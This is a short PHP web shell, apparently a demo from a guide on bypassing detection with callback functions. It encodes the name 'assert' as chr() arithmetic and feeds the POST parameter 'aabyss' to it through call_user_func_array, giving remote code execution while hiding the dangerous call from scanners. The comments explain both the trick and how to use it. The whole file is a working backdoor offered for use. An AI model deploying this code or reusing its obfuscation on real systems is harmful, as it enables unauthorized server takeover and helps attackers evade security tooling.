<?php
// Demo for Guide 4.1 call_user_func_array() | 手册 4.1 回调函数绕过
// ASCII编码解密后为 assert 高危函数
// 用法 Usage: POST aabyss=<php_code>
$f =  chr(98-1).chr(116-1).chr(116-1).chr(103-2).chr(112+2).chr(110+6);
call_user_func_array($f, array($_POST['aabyss']));
